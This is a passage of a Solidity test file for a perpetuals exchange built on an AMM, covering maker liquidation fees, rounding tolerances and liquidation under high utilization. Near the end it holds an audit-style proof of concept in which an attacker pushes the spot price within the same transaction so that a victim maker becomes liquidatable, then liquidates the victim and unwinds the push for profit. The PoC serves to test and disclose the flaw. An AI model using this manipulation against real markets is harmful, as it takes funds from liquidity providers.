        assertEq(perp.positionOwner(makerPos1Id), address(0));

        assertApproxEqAbs(
            makerFee + takerFee,
            makerBefore.value.fullMulDiv(FEES.liqFee(), E6),
            FEE_ROUNDING_TOLERANCE_PER_CALL * 2,
            "residual value is charged exactly once"
        );
    }

    /// @dev Each fee multiplication floors independently, allowing at most one fee atom of drift per call.
    uint256 internal constant FEE_ROUNDING_TOLERANCE_PER_CALL = 1;

    /// @dev Compares split and one-shot removal from the same snapshot.
    function _assertSplitFeesTelescope(uint256 posId, uint256[] memory sharesPct) internal {
        uint128 liquidity = fullMakerLiquidity(posId);
        uint256 snapshot = vm.snapshotState();

        uint256 splitTotal;
        uint128 liquidityRemoved;
        for (uint256 i; i < sharesPct.length; ++i) {
            uint128 amount = uint128(uint256(liquidity) * sharesPct[i] / 100);
            liquidityRemoved += amount;
            splitTotal += _liquidateMakerFee(posId, amount);
        }
        vm.revertToState(snapshot);

        uint256 oneShot = _liquidateMakerFee(posId, liquidityRemoved);
        vm.revertToState(snapshot);

        assertLe(
            splitTotal, oneShot + sharesPct.length * FEE_ROUNDING_TOLERANCE_PER_CALL, "split fees exceed one-shot fee"
        );
    }

    function _liquidateMakerFee(uint256 posId, uint128 liquidityAmount) internal returns (uint256 fee) {
        vm.recordLogs();
        vm.prank(LIQUIDATOR);
        perp.liquidateMaker(posId, LIQUIDATION_FEE_RECIPIENT, liquidityAmount);
        return _liqFeeFromLogs(address(perp), vm.getRecordedLogs(), IPerp.MakerLiquidated.selector);
    }

    /// @dev Creates a liquidatable maker with a long residual and remaining USD inventory.
    function _openLongResidualLiquidatableMaker() internal {
        taker2Params.perpDelta = -1e6;
        deal(USDC, TAKER_2_OPENER, TAKER_2_MARGIN);
        vm.startPrank(TAKER_2_OPENER);
        USDC.safeApprove(address(perp), TAKER_2_MARGIN);
        perp.openTaker(taker2Params);
        vm.stopPrank();

        uint128 liquidity = fullMakerLiquidity(makerPos1Id);
        vm.prank(MAKER_1_HOLDER);
        perp.adjustMaker(
            AdjustMakerParams({
                posId: makerPos1Id,
                marginDelta: 0,
                liquidityDelta: -int128(liquidity * 85 / 100),
                amt0Limit: 0,
                amt1Limit: 0,
                deadline: EXPIRE_AFTER
            })
        );
        assertGt(position(perp, makerPos1Id).delta.amount0(), 0, "long residual");

        // past the threshold so every partial in a split stays eligible
        updateBeacon(INITIAL_INDEX / 2);
        perp.touch();
        _erodeUntilHealthBelow(makerPos1Id, 0.85e6, 1 hours);
    }

    function _erodeUntilHealthBelow(uint256 posId, uint256 healthRatio, uint256 step) internal {
        for (uint256 i; i < 120 days / step; ++i) {
            if (_healthBelow(posId, healthRatio)) break;
            skip(step);
            perp.touch();
        }
        assertTrue(_healthBelow(posId, healthRatio), "health never eroded to target");
        assertTrue(perp.previewPosition(posId).liquidatable, "position not liquidatable");
    }

    function _healthBelow(uint256 posId, uint256 healthRatio) internal view returns (bool) {
        PositionPreview memory pv = perp.previewPosition(posId);
        return pv.equity < pv.value.fullMulDiv(healthRatio, E6).toInt256();
    }

    /// @dev V4 floors each removal's amounts, so residual, reserve and fee bases drift a few atoms per step.
    uint256 internal constant SPLIT_DUST_TOLERANCE = 16;

    /// @dev The residual a full removal would leave, valued at mark, and its taker liquidation buffer.
    function _residualAfterFullRemoval(Perp targetPerp, uint256 posId, uint256 markPrice)
        internal
        view
        returns (uint256 residualVal, uint256 reserve)
    {
        Maker memory maker = makerDetails(targetPerp, posId);
        (, uint160 sqrtPrice,,) = targetPerp.poolState();
        (uint256 perps,) = LiqAmts.getAmountsForLiquidity(
            sqrtPrice,
            TickMath.getSqrtPriceAtTick(maker.tickLower),
            TickMath.getSqrtPriceAtTick(maker.tickUpper),
            maker.liquidity
        );
        uint256 residual = (int256(position(targetPerp, posId).delta.amount0()) + perps.toInt256()).abs();
        residualVal = residual.fullMulDiv(markPrice, Q96);
        (, uint24 takerLiqMr,) = MARGIN_RATIOS.takerMarginRatios();
        reserve = residualVal.fullMulDivUp(takerLiqMr, E6);
    }

    function _erodeUntilEquityBelow(uint256 posId, int256 targetEquity, uint256 step) internal {
        for (uint256 i; i < 120 days / step; ++i) {
            if (perp.previewPosition(posId).equity < targetEquity) break;
            skip(step);
            perp.touch();
        }
        PositionPreview memory pv = perp.previewPosition(posId);
        assertLt(pv.equity, targetEquity, "equity never eroded to target");
        assertTrue(pv.liquidatable, "position not liquidatable");
    }

    function _shares(uint8[4] memory pcts) internal pure returns (uint256[] memory shares) {
        uint256 count;
        while (count < 4 && pcts[count] != 0) ++count;
        shares = new uint256[](count);
        for (uint256 i; i < count; ++i) {
            shares[i] = pcts[i];
        }
    }

    function fullMakerLiquidity(uint256 posId) internal view returns (uint128) {
        return makerDetails(perp, posId).liquidity;
    }

    function fullMakerLiquidity(Perp targetPerp, uint256 posId) internal view returns (uint128) {
        return makerDetails(targetPerp, posId).liquidity;
    }

    function deployPerpWithLiqFee(uint24 liqFee, string memory salt) internal returns (Perp targetPerp) {
        Modules memory targetModules = modules;
        targetModules.fees = new FlatFees(0.0001e6, 0.001e6, 0.01e6, 0.01e18, 0.01e18, liqFee);
        targetPerp = Perp(
            PERP_FACTORY.createPerp(
                PERP_OWNER,
                address(marketGovernor),
                targetModules,
                EMA_WINDOW,
                LATENCY,
                keccak256(bytes(salt)),
                openWithdrawalConfig()
            )
        );
    }

    function _liqFeeFromLogs(address market, Vm.Log[] memory logs, bytes32 sig) internal pure returns (uint256 fee) {
        for (uint256 i; i < logs.length; ++i) {
            if (logs[i].emitter == market && logs[i].topics[0] == sig) {
                (, fee) = abi.decode(logs[i].data, (uint128, uint256));
                return fee;
            }
        }
        revert("missing liquidation event");
    }

    uint256 internal utilizationNonce;

    function test_liquidateMaker_HighUtilizationDoesNotBlockLiquidation() public {
        SettableMarginRatios ratios = new SettableMarginRatios();
        Modules memory m = modules;
        m.marginRatios = ratios;
        m.priceImpact = new WidePriceImpact();
        perp = Perp(
            PERP_FACTORY.createPerp(
                PERP_OWNER,
                address(marketGovernor),
                m,
                EMA_WINDOW,
                LATENCY,
                "utilizationBlocksLiq",
                openWithdrawalConfig()
            )
        );
        uint256 posId = openUtilizationMaker();
        openUtilizationMaker();

        uint128 longSize = perp.capacity().long * 90 / 100;
        address taker = address(uint160(0xB0B0000 + ++utilizationNonce));
        deal(USDC, taker, 2_000e6);
        vm.startPrank(taker);
        USDC.safeApprove(address(perp), 2_000e6);
        perp.openTaker(
            OpenTakerParams({
                holder: taker,
                margin: 2_000e6,
                perpDelta: int256(uint256(longSize)),
                amt1Limit: type(uint256).max,
                maxTotalFee: type(uint256).max,
                deadline: EXPIRE_AFTER
            })
        );
        vm.stopPrank();

        PositionPreview memory preview = perp.previewPosition(posId);
        uint256 health = uint256(preview.equity).fullMulDiv(E6, preview.value);
        ratios.setMakerMarginRatios(uint24(health * 3), uint24(health * 2), 1);
        preview = perp.previewPosition(posId);
        assertTrue(preview.liquidatable);
        assertFalse(preview.backstoppable);

        uint128 liquidity = perp.makerDetails(posId).liquidity;
        perp.liquidateMaker(posId, LIQUIDATION_FEE_RECIPIENT, liquidity / 2);
        assertEq(perp.makerDetails(posId).liquidity, liquidity - liquidity / 2);
    }

    function openUtilizationMaker() internal returns (uint256 posId) {
        address maker = address(uint160(0xA0A0000 + ++utilizationNonce));
        deal(USDC, maker, 400e6);
        vm.startPrank(maker);
        USDC.safeApprove(address(perp), 400e6);
        posId = perp.openMaker(
            OpenMakerParams({
                holder: maker,
                margin: 400e6,
                tickLower: 38700,
                tickUpper: 39540,
                liquidity: 335e6,
                maxAmt0In: MAX_AMT0_IN,
                maxAmt1In: MAX_AMT1_IN,
                deadline: EXPIRE_AFTER
            })
        );
        vm.stopPrank();
    }

    address internal spotPusher = makeAddr("spotPusher");
    uint256 internal spotNonce;

    /// PoC (CAI-H): maker health depends on the live AMM price, not only on the mark. For a net-short maker,
    /// `valPnl` values the position at `(|delta0| - perps(ammPrice)) * mark`, so a same-transaction push inside the
    /// price-impact band raises the value term while the mark stays fixed. Health drops across the liquidation
    /// line, the maker is liquidated, and the push is unwound.
    function test_liquidateMaker_PoC_SpotPushManufacturesLiquidationEligibility() public {
        uint256 victimId = openNetShortMaker();
        topUpUntilNotLiquidatable(victimId, 0.9025e6);
        PositionPreview memory before = perp.previewPosition(victimId);
        assertFalse(before.liquidatable, "victim is not liquidatable before the push");
        uint256 healthBefore = uint256(before.equity).fullMulDiv(1e6, before.value);

        deal(USDC, spotPusher, 10_000e6);
        uint256 startBalance = USDC.balanceOf(spotPusher);
        uint256 pushId = spotBuyTo(before.markPrice.mulWad(1.019e18), spotPusher);

        PositionPreview memory pushed = perp.previewPosition(victimId);
        assertEq(pushed.markPrice, before.markPrice, "the mark does not move");
        assertTrue(pushed.liquidatable, "the push alone makes the victim liquidatable");
        uint256 healthPushed = uint256(pushed.equity).fullMulDiv(1e6, pushed.value);

        // A net-short maker valued on the uncovered branch cannot improve health by removing part of its range,
        // so the eligible action is the full liquidation, which converts the residual to a taker.
        uint128 liquidity = perp.makerDetails(victimId).liquidity;
        vm.prank(spotPusher);
        perp.liquidateMaker(victimId, spotPusher, liquidity);
        assertEq(perp.makerDetails(victimId).liquidity, 0, "victim's range is removed");

        // Unwind back to the mark. The victim's range is gone, so the book is thinner than during the push;
        // anything left over is valued at the unchanged mark.
        (, uint160 sqrtPrice,, uint128 active) = perp.poolState();
        uint256 back = SqrtPriceMath.getAmount0Delta(uint160(before.markPrice.mulSqrt(Q96)), sqrtPrice, active, false);
        uint256 pushSize = uint256(int256(perp.positions(pushId).delta.amount0()));
        if (back > pushSize) back = pushSize;
        vm.prank(spotPusher);
        perp.adjustTaker(AdjustTakerParams(pushId, 0, -int256(back), 0, type(uint256).max, true, EXPIRE_AFTER));
        int256 leftover = perp.positionOwner(pushId) == address(0) ? int256(0) : perp.previewPosition(pushId).equity;
        int256 pusherPnl = int256(USDC.balanceOf(spotPusher)) + leftover - int256(startBalance);

        console2.log("victim equity / value before push", uint256(before.equity), before.value);
        console2.log("victim equity / value after push ", uint256(pushed.equity), pushed.value);
        console2.log("victim health before push (1e6)", healthBefore);
        console2.log("victim health after push  (1e6)", healthPushed);
        console2.log("mark unchanged", before.markPrice * 1e6 / Q96);
        console2.log("pusher PnL incl. fee and leftover at mark (USDC atoms)");
        console2.logInt(pusherPnl);
        assertLt(healthPushed, healthBefore, "a spot push lowers maker health at a fixed mark");
    }

    /// Production modules, 2% band and clamp, maker ratios 100/90/80%. Honest ranges span the price and sit on both
    /// sides of it. The victim deposits a one-sided range above the price; the index then rises 3x and takers buy the pool
    /// up to it, so the range sells most of its perps and the maker is left net short, valued on the uncovered
    /// branch of `valPnl`.
    function openNetShortMaker() internal returns (uint256 victimId) {
        SettableMarginRatios ratios = new SettableMarginRatios();
        ratios.setMakerMarginRatios(1e6, 0.9e6, 0.8e6);
        ratios.setTakerMarginRatios(0.1e6, 0.07e6, 0.04e6);
        Modules memory m = modules;
        m.marginRatios = ratios;
        m.pricing = new ProductionPricing(address(this), 0.02e18);
        m.priceImpact = new ProductionPriceImpact(address(this), 0.02e18);
        m.funding = new ProductionFunding(address(this), 0.05e18, 1e18);
        m.fees = new ProductionFees(
            address(this),
            100,
            1000,
            ProductionFees.LpFeeConfig({
                startFee: 5000,
                targetFee: 100,
                liquidityDecay: 15000000,
                volatilityScaler: 200000,
                maxFeeMultiplier: 1500000
            }),
            0.8e18,
            0.0125e18,
            0.45e18,
            5000
        );
        perp = Perp(
            PERP_FACTORY.createPerp(
                PERP_OWNER, address(marketGovernor), m, EMA_WINDOW, LATENCY, "spotMaker", openWithdrawalConfig()
            )
        );
        spotMaker(36870, 55020, 1e9, 1_000_000e6);
        spotMaker(30000, 39000, 5e9, 1_000_000e6); // depth below the price backs long closes
        spotMaker(55020, 60000, 1e10, 1_000_000e6); // depth above the final price backs short closes
        victimId = spotMaker(39150, 52980, 1e9, 4_000e6);
        updateBeacon(INITIAL_INDEX * 3);
        // Active liquidity changes as the buy enters the victim's range, so step until the pool sits at the mark.
        uint256 mark = perp.previewPosition(victimId).markPrice;
        for (uint256 i; i < 8; ++i) {
            (,, uint256 ammPrice,) = perp.poolState();
            if (ammPrice >= mark.mulWad(0.9999e18)) break;
            spotBuyTo(mark, makeAddr("buyer"));
        }
        (,, uint256 settled,) = perp.poolState();
        assertApproxEqRel(settled, mark, 0.0001e18, "the pool sits at the mark before the attack");
    }

    function spotMaker(int24 tickLower, int24 tickUpper, uint128 liquidity, uint128 margin)
        internal
        returns (uint256 posId)
    {
        address holder = address(uint160(0x5B0000 + ++spotNonce));
        deal(USDC, holder, margin);
        vm.startPrank(holder);
        USDC.safeApprove(address(perp), margin);
        posId = perp.openMaker(
            OpenMakerParams(holder, margin, tickLower, tickUpper, liquidity, MAX_AMT0_IN, MAX_AMT1_IN, EXPIRE_AFTER)
        );
        vm.stopPrank();
    }

    /// Buys toward `targetPrice` (X96) in one long opened by `buyer`, sized from the active liquidity.
    function spotBuyTo(uint256 targetPrice, address buyer) internal returns (uint256 posId) {
        (, uint160 sqrtPrice,, uint128 liquidity) = perp.poolState();
        uint160 sqrtTarget = uint160(targetPrice.mulSqrt(Q96));
        uint256 perps = SqrtPriceMath.getAmount0Delta(sqrtPrice, sqrtTarget, liquidity, false);
        uint128 margin = uint128(perps.fullMulDiv(targetPrice, Q96) / 5 + 100e6);
        if (USDC.balanceOf(buyer) < margin) deal(USDC, buyer, margin);
        vm.startPrank(buyer);
        USDC.safeApprove(address(perp), type(uint256).max);
        posId = perp.openTaker(
            OpenTakerParams(buyer, margin, int256(perps), type(uint256).max, type(uint256).max, EXPIRE_AFTER)
        );
        vm.stopPrank();
    }

    /// Deposits margin until maker health reaches `targetHealth` (1e6 = 100%) and the position is not liquidatable.
    function topUpUntilNotLiquidatable(uint256 posId, uint256 targetHealth) internal {
        PositionPreview memory pv = perp.previewPosition(posId);
        int256 needed = int256(pv.value.fullMulDiv(targetHealth, 1e6)) - pv.equity;
        address owner = perp.positionOwner(posId);
        if (needed > 0) {
            deal(USDC, owner, uint256(needed));
            vm.startPrank(owner);
            USDC.safeApprove(address(perp), uint256(needed));
            perp.adjustMaker(AdjustMakerParams(posId, int128(needed), 0, 0, 0, EXPIRE_AFTER));
            vm.stopPrank();
        }
    }
}
